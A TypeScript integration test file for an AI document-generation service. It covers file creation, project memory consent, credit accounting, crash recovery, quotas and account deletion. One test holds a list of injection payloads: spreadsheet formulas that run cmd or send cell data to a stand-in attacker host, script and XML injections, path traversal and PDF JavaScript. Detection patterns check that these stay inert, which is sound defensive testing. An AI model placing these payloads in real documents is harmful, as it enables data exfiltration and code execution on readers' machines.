import {
  LibrarySchema,
  MAX_FILES_PER_PROJECT,
  MAX_STORED_BYTES,
  type AccountExport,
  type ArtifactPreview,
  type CreditStatement,
  type DocumentPlan,
  type Job,
  type Library,
  type TaskRequest,
  type Uuid,
} from '@ai-hub/contracts';
import { samplePlanFor } from '@ai-hub/fixtures';
import { createMockProvider, type ModelCall, type ModelProvider } from '@ai-hub/providers';
import { createHash, randomUUID } from 'node:crypto';
import { afterEach, describe, expect, it } from 'vitest';
import { createEngine } from '../../apps/api/src/engine.ts';
import {
  createTestServer,
  start,
  taskRequest,
  type Person,
  type TestServer,
} from '../../apps/api/test/support.ts';
import { readZip } from '../../packages/fixtures/test/zip.ts';
import type { Pool } from '../../packages/storage/src/index.ts';
import { canRunPostgres } from '../../packages/storage/test/cluster.ts';
import { auditLedger, openAsOwner } from './ledger-audit.ts';

const PRICE = 10;
const FORMATS = ['docx', 'xlsx', 'pptx', 'pdf'] as const;

/**
 * Reads what the tables say about tasks that create files, without any code of the product. Empty
 * if a file, its event, its charge and its run tell the same story (ADR-018).
 */
const auditFiles = async (owner: Pool): Promise<string[]> => {
  const { rows } = await owner.query<{ problem: string }>(
    `WITH told AS (
       SELECT runs.id, runs.owner_id, runs.status, runs.finished_at,
         reservations.status AS booked, coalesce(settled_amount, 0) AS charged,
         (SELECT count(*) FROM run_events WHERE run_id = runs.id
            AND event->>'kind' = 'artifact.ready') AS delivered,
         (SELECT count(*) FROM artifacts WHERE run_id = runs.id) AS kept,
         (SELECT count(*) FROM deleted_items d JOIN run_events e ON e.run_id = runs.id
            WHERE d.owner_id = runs.owner_id AND d.kind = 'artifact'
            AND e.event->'payload'->'artifact'->>'id' = d.id::text) AS deleted
       FROM runs JOIN reservations ON reservations.run_id = runs.id WHERE task_type = 'create'
     )
     SELECT 'charged without a file: ' || id AS problem FROM told WHERE charged > 0 AND delivered = 0
     UNION ALL SELECT 'more than one file: ' || id FROM told WHERE delivered > 1
     UNION ALL SELECT 'a wrong price: ' || id FROM told WHERE charged NOT IN (0, ${PRICE})
     UNION ALL SELECT 'completed without a charged file: ' || id FROM told
       WHERE status = 'completed' AND (delivered <> 1 OR charged <> ${PRICE})
     UNION ALL SELECT 'delivered and given back: ' || id FROM told
       WHERE delivered = 1 AND booked = 'released'
     UNION ALL SELECT 'a file and its event differ: ' || id FROM told
       WHERE finished_at IS NOT NULL AND delivered <> kept + deleted
     UNION ALL SELECT 'the space does not match the bytes: ' || id FROM artifacts
       WHERE size_bytes <> octet_length(content)
         OR sha256 <> encode(sha256(content), 'hex')`,
  );
  return rows.map(({ problem }) => problem);
};

/** All bytes of a person as they lie in the tables: uploads, created files and previews. */
const bytesOf = async (owner: Pool, person: Person): Promise<number> => {
  const { rows } = await owner.query<{ bytes: number }>(
    `SELECT ((SELECT coalesce(sum(octet_length(content)), 0) FROM files WHERE owner_id = $1)
       + (SELECT coalesce(sum(octet_length(content) + octet_length(preview)), 0)
          FROM artifacts WHERE owner_id = $1))::int AS bytes`,
    [person.account.id],
  );
  return rows[0]?.bytes ?? -1;
};

/** The simulated model, which describes whatever file a test wants and remembers its input. */
const createWatchedModel = () => {
  const mock = createMockProvider({ pause: async () => undefined });
  const seen: { readonly request: TaskRequest; readonly call: ModelCall | undefined }[] = [];
  const plans = new Map<string, DocumentPlan>();
  const provider: ModelProvider = {
    ...mock,
    stream: (request, signal, call) => {
      seen.push({ request, call });
      return mock.stream(request, signal, call);
    },
    describeDocument: async (request, format, _signal, call) => {
      seen.push({ request, call });
      return JSON.stringify(plans.get(request.prompt) ?? samplePlanFor(format, call.locale));
    },
  };
  return { provider, seen, plans };
};

const createTask = (prompt: string, changes: Partial<TaskRequest> = {}): TaskRequest =>
  taskRequest(prompt, {
    modelId: 'mock-model-a',
    taskType: 'create',
    outputFormat: 'pdf',
    toolPolicy: { allowedCapabilities: ['tools'], requireApproval: true },
    ...changes,
  });

/** Phase 3 through the real server, its engine and a real PostgreSQL, by the QA role (P3-04). */
describe.skipIf(!canRunPostgres)('created files, projects and memory', { timeout: 120_000 }, () => {
  let server: TestServer | undefined;
  let owner: Pool | undefined;
  const open = async (provider: ModelProvider = createWatchedModel().provider) => {
    server = await createTestServer({ engine: createEngine({ provider, pauseMs: 1 }) });
    owner = openAsOwner(server.cluster.ownerUrl);
    return { server, owner };
  };
  afterEach(async () => {
    await owner?.end();
    await server?.stop();
    server = undefined;
    owner = undefined;
  });

  const libraryOf = async (person: Person): Promise<Library> =>
    LibrarySchema.parse(await person.json('GET', '/library'));
  const consent = (person: Person, granted: boolean, memoryRevision: number) =>
    person.json<Library>('PUT', '/consents/project-memory', {
      granted,
      consentVersion: 'test-1',
      displayedLocale: 'id',
      memoryRevision,
      epoch: person.account.epoch,
    });
  const addProject = async (person: Person, title = 'Proyek'): Promise<Uuid> => {
    const id = randomUUID();
    await person.json('POST', '/projects', { id, title, epoch: person.account.epoch });
    return id;
  };
  const addNote = async (person: Person, projectId: Uuid, text: string, memoryRevision = 1) => {
    const id = randomUUID();
    const { epoch } = person.account;
    await person.json('PUT', `/projects/${projectId}/notes/${id}`, { text, memoryRevision, epoch });
    return id;
  };
  const upload = (person: Person, projectId: Uuid, content: string | Buffer, name = 'data.txt') => {
    const id = randomUUID();
    const contentBase64 = Buffer.from(content).toString('base64');
    const body = { id, name, contentBase64, memoryRevision: 1, epoch: person.account.epoch };
    return person
      .send('POST', `/projects/${projectId}/files`, body)
      .then(({ status }) => ({ id, status }));
  };
  const remove = (person: Person, path: string) =>
    person.json<Library>('DELETE', path, { epoch: person.account.epoch });
  const finish = (pool: Pool) =>
    expect
      .poll(
        async () => (await pool.query('SELECT FROM runs WHERE finished_at IS NULL')).rowCount ?? 0,
        { timeout: 30_000 },
      )
      .toBe(0);
  const eventsOf = async (pool: Pool, runId: Uuid | null = null): Promise<number> => {
    const { rows } = await pool.query<{ count: number }>(
      'SELECT count(*)::int AS count FROM run_events WHERE $1::uuid IS NULL OR run_id = $1',
      [runId],
    );
    return rows[0]?.count ?? 0;
  };
  const isFinished = async (pool: Pool, runId: Uuid): Promise<boolean> =>
    (await pool.query('SELECT FROM runs WHERE id = $1 AND finished_at IS NOT NULL', [runId]))
      .rowCount === 1;
  const forgetAttempts = (pool: Pool) => pool.query('DELETE FROM auth.rate_limits');

  const expectConsistent = async (pool: Pool, people: readonly Person[]): Promise<void> => {
    expect(await auditFiles(pool)).toEqual([]);
    const { problems, people: credits } = await auditLedger(pool);
    expect(problems).toEqual([]);
    for (const person of people) {
      const { balance } = await person.json<CreditStatement>('GET', '/credits');
      expect(balance).toMatchObject(credits.get(person.account.id) ?? {});
      expect((await libraryOf(person)).storedBytes).toBe(await bytesOf(pool, person));
    }
  };

  /** Everything that must stay text, at every place of a plan that takes text. */
  const HOSTILE = [
    "=cmd|' /C calc'!A0",
    '=HYPERLINK("https://penyerang.invalid/?x="&A1,"klik")',
    '+WEBSERVICE("https://penyerang.invalid")',
    "@SUM(1+1)*cmd|' /C calc'!A0",
    '\t=1+1',
    '<script>fetch("https://penyerang.invalid")</script>',
    '</a:t></w:t></t><Relationship TargetMode="External" Target="https://penyerang.invalid"/>',
    '../../../etc/passwd',
    'C:\\Windows\\System32\\drivers\\etc\\hosts',
    '(x) /JS (app.alert(1)) /S /JavaScript >> endobj',
    '{{constructor.constructor("return process")()}}',
    '\u202Egpj.exe',
  ];
  const hostilePlan = (format: DocumentPlan['format']): DocumentPlan => {
    const title = '../..\\=1+1 <img src=x onerror=alert(1)> laporan';
    // Tabs are not allowed in one line, so they go into the longer texts only.
    const lines = HOSTILE.filter((text) => !text.includes('\t'));
    if (format === 'xlsx') {
      const cells = HOSTILE.map((value) => [
        { type: 'text' as const, value },
        { type: 'number' as const, value: 1 },
      ]);
      return {
        format,
        title,
        sheets: [
          {
            name: "=1+1 <b>'x' &",
            columns: [
              { header: lines[0] ?? '', format: 'general' },
              { header: lines[1] ?? '', format: 'integer' },
            ],
            rows: cells,
            chart: {
              type: 'bar',
              title: lines[2] ?? '',
              labelColumn: 0,
              valueColumns: [1],
              firstRow: 0,
              lastRow: cells.length - 1,
            },
          },
        ],
      };
    }
    if (format === 'pptx') {
      return {
        format,
        title,
        slides: [
          { layout: 'title', title: lines[0] ?? '', subtitle: lines[1], notes: HOSTILE.join('\n') },
          { layout: 'bullets', title: lines[2] ?? '', bullets: lines.slice(0, 8) },
          { layout: 'table', title: lines[3] ?? '', header: ['=1', 'b'], rows: [['=1', '@x']] },
          {
            layout: 'chart',
            title: lines[4] ?? '',
            chartType: 'pie',
            labels: lines.slice(0, 6).map((text) => text.slice(0, 60)),
            series: [{ name: '=1+1', values: [1, 2, 3, 4, 5, 6] }],
          },
        ],
      };
    }
    return {
      format,
      title,
      blocks: [
        { type: 'heading', level: 1, text: lines[0] ?? '' },
        { type: 'paragraph', text: HOSTILE.join('\n'), footnote: lines[1] },
        { type: 'list', isNumbered: true, items: [...lines] },
        { type: 'table', header: ['=1+1', '@x'], rows: HOSTILE.map((text) => [text, text]) },
      ],
    };
  };
  const textsOf = (value: unknown): string[] =>
    typeof value === 'string'
      ? [value]
      : value && typeof value === 'object'
        ? Object.values(value).flatMap(textsOf)
        : [];

  it('keeps hostile content of a model as text, from the plan to the download', async () => {
    const model = createWatchedModel();
    const { server, owner } = await open(model.provider);
    const person = await server.addPerson(100);
    for (const format of FORMATS) {
      model.plans.set(`jahat ${format}`, hostilePlan(format));
      const { id } = await start(person, createTask(`jahat ${format}`, { outputFormat: format }));
      await person.events(id);
      const artifact = (await libraryOf(person)).artifacts.find(({ jobId }) => jobId === id);
      // Nothing of the title but its letters and digits is in the name.
      expect(artifact?.displayName).toBe(`1-1-img-src-x-onerror-alert-1-laporan.${format}`);

      const path = `/artifacts/${artifact?.id ?? ''}`;
      const response = await person.send('GET', `${path}/download`);
      expect(response.headers.get('content-type')).toBe('application/octet-stream');
      expect(response.headers.get('content-disposition')).toMatch(/^attachment; /);
      expect(response.headers.get('x-content-type-options')).toBe('nosniff');
      const bytes = Buffer.from(await response.arrayBuffer());
      expect(createHash('sha256').update(bytes).digest('hex')).toBe(artifact?.sha256);

      const structure: string[] = [];
      if (format === 'pdf') {
        structure.push(bytes.toString('latin1'));
        expect(structure[0]).not.toMatch(
          /\/(JS|JavaScript|URI|Launch|OpenAction|AA|EmbeddedFile|SubmitForm|GoToR|Annots)\b/,
        );
      } else {
        for (const [name, content] of readZip(bytes)) {
          expect(name).toMatch(/^(\[Content_Types\]\.xml|_rels|docProps|word|xl|ppt)/);
          expect(name).not.toMatch(/\.\.|\\|vba|externalLink|activeX|\.bin$|^\//i);
          if (name.endsWith('.xlsx')) continue;
          const text = content.toString('utf8');
          structure.push(text);
          expect(text, name).not.toMatch(
            /<[^>]*\bTargetMode=|<!DOCTYPE|<!ENTITY|<script|hlinkClick/,
          );
          for (const [formula] of text.matchAll(/<(?:c:)?f>[^<]*</g)) {
            expect(formula, name).not.toMatch(/cmd|HYPERLINK|WEBSERVICE/);
          }
          if (/worksheets\/sheet\d+\.xml$/.test(name)) expect(text).not.toContain('<f>');
          for (const [, target = ''] of text.matchAll(/<Relationship [^>]*Target="([^"]*)"/g)) {
            expect(target, name).not.toMatch(/^[a-z]+:|^\/\/|\\/i);
          }
        }
      }

      // The preview has every text as data. The page draws it as text only.
      const preview = await person.json<ArtifactPreview>('GET', `${path}/preview`);
      const shown = textsOf(preview).join('\n');
      expect(shown).toContain('=HYPERLINK("https://penyerang.invalid');
      expect(preview.isPartial).toBe(false);
    }
    expect((await person.json<CreditStatement>('GET', '/credits')).balance.settled).toBe(40);
    await expectConsistent(owner, [person]);
  });

  it('gives a model only what was chosen, from the own project, and names exactly that', async () => {
    const model = createWatchedModel();
    const { server, owner } = await open(model.provider);
    const [person, stranger] = [await server.addPerson(500), await server.addPerson(500)];
    for (const each of [person, stranger]) await consent(each, true, 0);
    const [own, other, foreign] = [
      await addProject(person, 'Satu'),
      await addProject(person, 'Dua'),
      await addProject(stranger, 'Asing'),
    ];
    const wanted = await addNote(person, own, 'kopi TANDA-COCOK');
    await addNote(person, own, 'teh TANDA-TIDAK-COCOK');
    await addNote(person, other, 'kopi TANDA-PROYEK-LAIN');
    await addNote(stranger, foreign, 'kopi TANDA-ORANG-LAIN');
    const { id: attached } = await upload(person, own, 'gula TANDA-LAMPIRAN');
    const { id: unattached } = await upload(person, own, 'kopi TANDA-TAK-DILAMPIRKAN');
    const { id: fileElsewhere } = await upload(person, other, 'kopi TANDA-BERKAS-LAIN');
    const { id: strangersFile } = await upload(stranger, foreign, 'kopi TANDA-BERKAS-ASING');
    const memoryRevision = 1;

    const cases: readonly {
      readonly changes: Partial<TaskRequest>;
      readonly marks: readonly string[];
      readonly used: readonly Uuid[] | undefined;
    }[] = [
      { changes: {}, marks: [], used: undefined },
      { changes: { projectId: own }, marks: [], used: undefined },
      {
        changes: { projectId: own, attachmentIds: [attached], memoryRevision },
        marks: ['TANDA-LAMPIRAN'],
        used: [attached],
      },
      {
        changes: { projectId: own, memoryScope: 'project', memoryRevision },
        marks: ['TANDA-COCOK', 'TANDA-TAK-DILAMPIRKAN'],
        used: [wanted, unattached],
      },
      {
        changes: {
          projectId: own,
          memoryScope: 'project',
          attachmentIds: [attached],
          memoryRevision,
        },
        marks: ['TANDA-LAMPIRAN', 'TANDA-COCOK', 'TANDA-TAK-DILAMPIRKAN'],
        used: [attached, wanted, unattached],
      },
    ];
    for (const [index, { changes, marks, used }] of cases.entries()) {
      for (const taskType of ['create', 'ask'] as const) {
        const prompt = `Tulis tentang kopi, nomor ${index} ${taskType}`;
        const request =
          taskType === 'create'
            ? createTask(prompt, changes)
            : taskRequest(prompt, { modelId: 'mock-model-a', ...changes });
        const { id } = await start(person, request);
        const events = await person.events(id);
        expect(events.at(-1)?.kind).toBe('run.completed');
        const calls = model.seen.filter((call) => call.request.prompt === prompt);
        expect(calls).toHaveLength(taskType === 'create' ? 2 : 1);
        for (const { request: asked, call } of calls) {
          const given = (call?.given ?? []).map(({ text }) => /TANDA-[A-Z-]+/.exec(text)?.[0]);
          expect(new Set(given)).toEqual(new Set(marks));
          // Apart from the question, and never inside it.
          expect(JSON.stringify(asked)).not.toContain('TANDA-');
        }
        const named = events.flatMap((event) =>
          event.kind === 'context.used'
            ? [event.payload.items.map(({ sourceId }) => sourceId).toSorted()]
            : [],
        );
        expect(named).toEqual(used ? [used.toSorted()] : []);
        expect(JSON.stringify(events)).not.toContain('TANDA-');
      }
    }

    // None of these may start, whatever way the page would ask.
    const before = model.seen.length;
    const { epoch } = person.account;
    const refused: readonly Partial<TaskRequest>[] = [
      { projectId: own, attachmentIds: [fileElsewhere], memoryRevision },
      { projectId: own, attachmentIds: [strangersFile], memoryRevision },
      { projectId: own, attachmentIds: [attached, strangersFile], memoryRevision },
      { projectId: foreign, memoryScope: 'project', memoryRevision },
      { projectId: own, memoryScope: 'project' },
      { projectId: own, memoryScope: 'project', memoryRevision: 0 },
      { projectId: own, memoryScope: 'project', memoryRevision: 2 },
      { attachmentIds: [attached], memoryRevision },
      { memoryScope: 'project', memoryRevision },
    ];
    for (const changes of refused) {
      const request = createTask('Tulis tentang kopi', changes);
      const asked = await person.send('POST', '/estimates', { request, epoch });
      expect(asked.ok, JSON.stringify(changes)).toBe(false);
      // Also with an estimate that was given for a harmless task.
      const { estimateId } = await person.json<{ estimateId: Uuid }>('POST', '/estimates', {
        request: createTask('Tulis tentang kopi'),
        epoch,
      });
      const started = await person.send('POST', '/runs', { request, estimateId, epoch });
      expect(started.ok, JSON.stringify(changes)).toBe(false);
    }
    expect(model.seen).toHaveLength(before);
    await finish(owner);
    await expectConsistent(owner, [person, stranger]);
  });

  it('leaves nothing half done, whenever a person stops, deletes or withdraws', async () => {
    const { server, owner } = await open();
    const people: Person[] = [];
    for (let index = 0; index < 4; index += 1) people.push(await server.addPerson(2_000));
    const seen: Record<string, number> = {};
    const revisions = new Map(people.map((person) => [person, 0]));
    const actions = ['stop', 'note', 'file', 'project', 'withdraw'] as const;
    const round = async (person: Person, index: number): Promise<void> => {
      let revision = revisions.get(person) ?? 0;
      const { epoch } = person.account;
      await consent(person, true, revision);
      revision += 1;
      const projectId = await addProject(person);
      const note = await addNote(person, projectId, 'kopi susu', revision);
      const fileId = randomUUID();
      await person.json('POST', `/projects/${projectId}/files`, {
        id: fileId,
        name: 'harga.csv',
        contentBase64: Buffer.from('kopi,18000').toString('base64'),
        memoryRevision: revision,
        epoch,
      });
      const { id } = await start(
        person,
        createTask('Laporan kopi', {
          outputFormat: FORMATS[index % 4] ?? 'pdf',
          projectId,
          memoryScope: 'project',
          attachmentIds: [fileId],
          memoryRevision: revision,
        }),
      );
      const action = actions[index % actions.length] ?? 'stop';
      // After the first event of the task, its second and so on, and in the last rounds after its end.
      const turn = Math.floor(index / actions.length) % 20;
      const step = turn < 16 ? turn : Infinity;
      await expect
        .poll(async () => (await eventsOf(owner, id)) >= step || (await isFinished(owner, id)), {
          interval: 1,
          timeout: 20_000,
        })
        .toBe(true);
      if (action === 'stop') await person.json('POST', `/runs/${id}/cancel`);
      if (action === 'note') await remove(person, `/projects/${projectId}/notes/${note}`);
      if (action === 'file') await remove(person, `/files/${fileId}`);
      if (action === 'project') await remove(person, `/projects/${projectId}`);
      // Whoever still wants consent off gets it, whatever the task does at this moment.
      if (action === 'withdraw') await consent(person, false, revision);
      const { rows: stored } = await owner.query<{ last: number | null }>(
        'SELECT max(seq) AS last FROM run_events WHERE run_id = $1',
        [id],
      );
      const last = stored[0]?.last ?? 0;
      if (action !== 'withdraw') await consent(person, false, revision);
      revisions.set(person, revision + 1);

      const events = await person.events(id);
      const late = events.filter(({ seq }) => seq > last);
      const gone: readonly Uuid[] = {
        stop: [],
        note: [note],
        file: [fileId],
        project: [note, fileId],
      }[action === 'withdraw' ? 'project' : action];
      const { status, error } = await person.json<Job>('GET', `/runs/${id}`);
      const given = events.flatMap((event) =>
        event.kind === 'context.used' ? event.payload.items.map(({ sourceId }) => sourceId) : [],
      );
      if (gone.some((item) => given.includes(item)) || action === 'stop') {
        // The task was given what is gone now, or was stopped, so nothing but its end can follow.
        const isEnd = /^(run\.(cancelled|completed|failed)|usage\.reported)$/;
        expect(
          late.map(({ kind }) => kind).filter((kind) => !isEnd.test(kind)),
          action,
        ).toEqual([]);
        expect(error, action).toBeUndefined();
      } else {
        // It was too early to get it. A note is left out, and the task goes on with the file alone.
        // Without the rest it cannot start.
        if (action !== 'note') expect(status, action).not.toBe('completed');
      }
      const key = `${status}${events.some(({ kind }) => kind === 'artifact.ready') ? ' with file' : ''}`;
      seen[key] = (seen[key] ?? 0) + 1;
    };
    for (let index = 0; index < 160; index += people.length) {
      await Promise.all(people.map((person, offset) => round(person, index + offset)));
      await forgetAttempts(owner);
    }
    await finish(owner);
    await expectConsistent(owner, people);
    for (const table of ['notes', 'files']) {
      expect((await owner.query(`SELECT FROM ${table}`)).rowCount, table).toBe(0);
    }
    for (const person of people) {
      const { balance } = await person.json<CreditStatement>('GET', '/credits');
      expect(balance.reserved).toBe(0);
    }
    // The actions really came at different moments of the tasks.
    expect(seen['cancelled'] ?? 0).toBeGreaterThan(10);
    expect(seen['completed with file'] ?? 0).toBeGreaterThanOrEqual(20);
  });

  it('adds up after the server was killed at many moments of tasks that create files', async () => {
    const { server, owner } = await open();
    const people = await Promise.all(Array.from({ length: 4 }, () => server.addPerson(5_000)));
    const seen: Record<string, number> = {};
    const startAll = () =>
      Promise.all(
        // Two for each person, because nobody has more than three unfinished ones.
        people.flatMap((person, index) =>
          [index, index + 1].map((format) =>
            start(person, createTask('Laporan', { outputFormat: FORMATS[format % 4] ?? 'pdf' })),
          ),
        ),
      );
    // How much eight tasks write if nobody disturbs them.
    await startAll();
    await finish(owner);
    let known = await eventsOf(owner);
    const all = known;
    for (const share of [0.02, 0.1, 0.25, 0.4, 0.55, 0.7, 0.8, 0.87, 0.93, 0.97]) {
      await forgetAttempts(owner);
      await server.crashDuring(async () => {
        // A new process is slow at first.
        for (const person of people) await person.json('GET', '/credits');
        await startAll();
        await expect
          .poll(() => eventsOf(owner), { interval: 1, timeout: 20_000 })
          .toBeGreaterThanOrEqual(known + Math.ceil(all * share));
      }, 'stuck-engine');
      await finish(owner);
      await expectConsistent(owner, people);
      known = await eventsOf(owner);
    }
    const { rows } = await owner.query<{ status: string; count: number }>(
      'SELECT status, count(*)::int AS count FROM runs GROUP BY status',
    );
    for (const { status, count } of rows) seen[status] = count;
    expect(seen['failed'] ?? 0).toBeGreaterThan(10);
    // More than the eight of the start.
    expect(seen['completed'] ?? 0).toBeGreaterThan(8);
  });

  it('keeps the file and holds the credits after a crash between the file and the end', async () => {
    const { server, owner } = await open();
    const person = await server.addPerson(100);
    let id: Uuid = '';
    await server.crashDuring(async () => {
      const client = await owner.connect();
      try {
        const { estimateId, request, epoch } = await (async () => {
          const request = createTask('Laporan');
          const { epoch } = person.account;
          const estimate = await person.json<{ estimateId: Uuid }>('POST', '/estimates', {
            request,
            epoch,
          });
          return { ...estimate, request, epoch };
        })();
        ({ id } = await person.json<Job>('POST', '/runs', { request, estimateId, epoch }));
        // Only the end of the run needs this row, so it waits, and everything before it goes on.
        await client.query('BEGIN');
        await client.query('SELECT FROM allowances WHERE owner_id = $1 FOR UPDATE', [
          person.account.id,
        ]);
        const isStored = async () => (await owner.query('SELECT FROM artifacts')).rowCount ?? 0;
        await expect.poll(isStored, { interval: 5, timeout: 20_000 }).toBe(1);
      } finally {
        // The server dies first, and closing the connection gives the row back after that.
        setTimeout(() => client.release(true), 500);
      }
    }, 'stuck-engine');
    await finish(owner);
    const job = await person.json<Job>('GET', `/runs/${id}`);
    expect(job).toMatchObject({ status: 'failed', error: { code: 'UNKNOWN_USAGE' } });
    const { artifacts } = await libraryOf(person);
    expect(artifacts).toHaveLength(1);
    const file = await person.send('GET', `/artifacts/${artifacts[0]?.id ?? ''}/download`);
    expect(Buffer.from(await file.arrayBuffer()).toString('latin1')).toMatch(/^%PDF-/);
    const { balance } = await person.json<CreditStatement>('GET', '/credits');
    expect(balance).toMatchObject({ settled: 0, reserved: PRICE, available: 90 });
    await expectConsistent(owner, [person]);
  });

  it('never passes 20 MiB or 50 files while uploads and tasks fill the space together', async () => {
    const { server, owner } = await open();
    const person = await server.addPerson(2_000);
    await consent(person, true, 0);
    const [big, small] = [await addProject(person, 'Besar'), await addProject(person, 'Kecil')];
    const MIB = 1_048_576;
    for (let index = 0; index < 19; index += 1) {
      expect((await upload(person, big, Buffer.alloc(MIB, 'a'))).status).toBe(200);
    }
    for (let index = 0; index < MAX_FILES_PER_PROJECT - 2; index += 1) {
      expect((await upload(person, small, 'kopi')).status).toBe(200);
    }
    await forgetAttempts(owner);

    const done = new AbortController();
    let looks = 0;
    let most = 0;
    let mostFiles = 0;
    const watching = (async () => {
      while (!done.signal.aborted) {
        most = Math.max(most, await bytesOf(owner, person));
        const { rows } = await owner.query<{ count: number }>(
          'SELECT count(*)::int AS count FROM files GROUP BY project_id',
        );
        mostFiles = Math.max(mostFiles, ...rows.map(({ count }) => count));
        looks += 1;
      }
    })();
    const fillTheSpace = async () => {
      const uploads = Promise.all([
        ...Array.from({ length: 12 }, () => upload(person, big, Buffer.alloc(150_000, 'b'))),
        ...Array.from({ length: 12 }, () => upload(person, small, 'kopi')),
      ]);
      // As many at the same time as one person may have, and the next one as soon as one ends.
      const tasks = Promise.all(
        Array.from({ length: 3 }, async (_, line) => {
          for (let index = line; index < 24; index += 3) {
            const outputFormat = FORMATS[index % 4] ?? 'pdf';
            const { id } = await start(person, createTask('Laporan', { outputFormat }));
            await person.events(id);
          }
        }),
      );
      const [answers] = await Promise.all([uploads, tasks]);
      await finish(owner);
      return answers;
    };
    // Also after a failure, so that nothing asks the database while the test cleans up.
    const answers = await fillTheSpace().finally(async () => {
      done.abort();
      await watching;
    });

    expect(looks).toBeGreaterThan(5);
    expect(most).toBeLessThanOrEqual(MAX_STORED_BYTES);
    expect(mostFiles).toBe(MAX_FILES_PER_PROJECT);
    // Both kinds met the limit.
    expect(answers.slice(12).filter(({ status }) => status === 200)).toHaveLength(2);
    expect(answers.slice(0, 12).some(({ status }) => status === 409)).toBe(true);
    const { rows: ends } = await owner.query<{ status: string; code: string | null }>(
      'SELECT DISTINCT status, error_code AS code FROM runs',
    );
    expect(ends.toSorted((a, b) => (a.status < b.status ? -1 : 1))).toEqual([
      { status: 'completed', code: null },
      { status: 'failed', code: 'QUOTA_EXCEEDED' },
    ]);
    await expectConsistent(owner, [person]);
  });

  it('stores exactly as many files at once as there is room for, previews included', async () => {
    const { server, owner } = await open();
    const person = await server.addPerson(2_000);
    await consent(person, true, 0);
    const projectId = await addProject(person);
    const measure = await start(person, createTask('Laporan'));
    await person.events(measure.id);
    // Every file of this test has the same content, so it needs the same space.
    const each = await bytesOf(owner, person);
    const MIB = 1_048_576;
    const fill = async (bytes: number): Promise<void> => {
      for (let left = bytes; left > 0; left -= MIB) {
        const { status } = await upload(person, projectId, Buffer.alloc(Math.min(left, MIB), 'a'));
        expect(status).toBe(200);
      }
    };
    // One byte less than three files need, next to the one that is there.
    await fill(MAX_STORED_BYTES - 4 * each + 1);
    for (let round = 0; round < 20; round += 1) {
      const { artifacts } = await libraryOf(person);
      for (const { id } of artifacts.slice(1)) await remove(person, `/artifacts/${id}`);
      await Promise.all(Array.from({ length: 3 }, () => start(person, createTask('Laporan'))));
      await finish(owner);
      expect((await libraryOf(person)).artifacts, `round ${round}`).toHaveLength(3);
      expect(await bytesOf(owner, person)).toBe(MAX_STORED_BYTES - each + 1);
      await forgetAttempts(owner);
    }
    await expectConsistent(owner, [person]);
  });

  it('exports every byte, and keeps none of them after the account is deleted', async () => {
    const { server, owner } = await open();
    const [person, neighbor] = [await server.addPerson(100), await server.addPerson(100)];
    const planted = {
      project: 'Proyek-TANAM-1',
      note: 'kopi catatan-TANAM-2',
      file: 'kopi isi-TANAM-3',
      name: 'nama-TANAM-4.txt',
    };
    await consent(person, true, 0);
    const projectId = await addProject(person, planted.project);
    await addNote(person, projectId, planted.note);
    await upload(person, projectId, planted.file, planted.name);
    const stored: Buffer[] = [];
    for (const outputFormat of FORMATS) {
      const changes = {
        outputFormat,
        projectId,
        memoryScope: 'project',
        memoryRevision: 1,
      } as const;
      const { id } = await start(person, createTask('pertanyaan-TANAM-5 kopi', changes));
      await person.events(id);
    }
    const data = await person.json<AccountExport>('GET', '/me/data');
    expect(data.projects.map(({ title }) => title)).toEqual([planted.project]);
    expect(data.notes.map(({ text }) => text)).toEqual([planted.note]);
    expect(data.files.map(({ file }) => file.displayName)).toEqual([planted.name]);
    expect(Buffer.from(data.files[0]?.contentBase64 ?? '', 'base64').toString()).toBe(planted.file);
    expect(data.memoryConsents).toHaveLength(1);
    expect(data.artifacts).toHaveLength(FORMATS.length);
    for (const { artifact, contentBase64 } of data.artifacts) {
      const bytes = Buffer.from(contentBase64, 'base64');
      expect(createHash('sha256').update(bytes).digest('hex')).toBe(artifact.sha256);
      stored.push(bytes);
    }
    // The question itself is nowhere on the server, not even while the account exists.
    expect(await server.dump()).not.toContain('TANAM-5');

    await neighbor.json('POST', '/projects', {
      id: randomUUID(),
      title: 'Tetangga',
      epoch: neighbor.account.epoch,
    });
    expect((await person.send('DELETE', '/me/data')).status).toBe(204);
    const dump = await server.dump();
    expect(dump).not.toContain('TANAM');
    for (const text of Object.values(planted)) {
      expect(dump).not.toContain(Buffer.from(text).toString('hex'));
    }
    for (const bytes of stored) expect(dump).not.toContain(bytes.toString('hex').slice(100, 300));
    const { rows: tables } = await owner.query<{ name: string }>(
      `SELECT table_name AS name FROM information_schema.columns
       WHERE table_schema = 'public' AND column_name = 'owner_id'`,
    );
    const left: string[] = [];
    for (const { name } of tables) {
      const { rowCount } = await owner.query(`SELECT FROM ${name} WHERE owner_id = $1`, [
        person.account.id,
      ]);
      if (rowCount) left.push(name);
    }
    expect(left.toSorted()).toEqual(['allowances', 'consents', 'ledger_entries', 'reservations']);
    expect((await libraryOf(neighbor)).projects.map(({ title }) => title)).toEqual(['Tetangga']);
    expect(server.log.join('\n')).not.toMatch(/TANAM|laporan/i);
  });
});
